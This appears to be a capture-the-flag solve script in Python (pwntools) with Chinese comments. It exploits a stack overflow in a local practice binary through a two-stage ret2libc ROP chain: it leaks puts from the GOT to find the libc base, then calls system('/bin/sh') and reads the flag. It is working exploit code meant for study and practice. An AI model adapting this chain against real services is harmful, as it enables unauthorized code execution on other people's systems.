#!/usr/bin/env python3
"""ret2libc：階段1 ROP 洩漏 puts 的 libc 位址→算 libc base；階段2 ROP system("/bin/sh")。
pwntools 自動解析 ELF/符號；僅對自建 process 執行。模型對照：各大賽 pwn 題的 leak→ROP 骨架。"""
from pwn import *
context.arch='amd64'; context.log_level='warning'
e=ELF('./vuln'); libc=ELF('/lib/x86_64-linux-gnu/libc.so.6')
off=72                      # buf[64] + saved rbp[8]
pop_rdi=e.sym['gadget']     # 本題內附的 pop rdi;ret
ret=0x40101a                # 對齊用 ret（movaps 需 16-byte 對齊）
p=process('./vuln'); p.recvuntil(b'name?\n')
# 階段1：puts(puts@got) 洩漏，再回 main 二次溢位
p.send(b'A'*off+p64(pop_rdi)+p64(e.got['puts'])+p64(e.plt['puts'])+p64(e.sym['main']))
leak=u64(p.recv(6).ljust(8,b'\x00')); libc.address=leak-libc.sym['puts']
print("[*] puts@libc=%#x  libc_base=%#x  system=%#x"%(leak,libc.address,libc.sym['system']))
# 階段2：system("/bin/sh")
p.recvuntil(b'name?\n'); binsh=next(libc.search(b'/bin/sh\x00'))
p.send(b'A'*off+p64(ret)+p64(pop_rdi)+p64(binsh)+p64(libc.sym['system']))
sleep(0.6)   # 等 /bin/sh 起來
p.sendline(b'id; cat flag; echo PWNED_OK')
sleep(0.6); out=p.recv(timeout=3).decode(errors='replace')
print("[*] shell 輸出:")
for ln in out.strip().splitlines(): print("    "+ln)
p.close()
import sys; sys.exit(0 if 'PWNED_OK' in out and 'flag{' in out else 1)
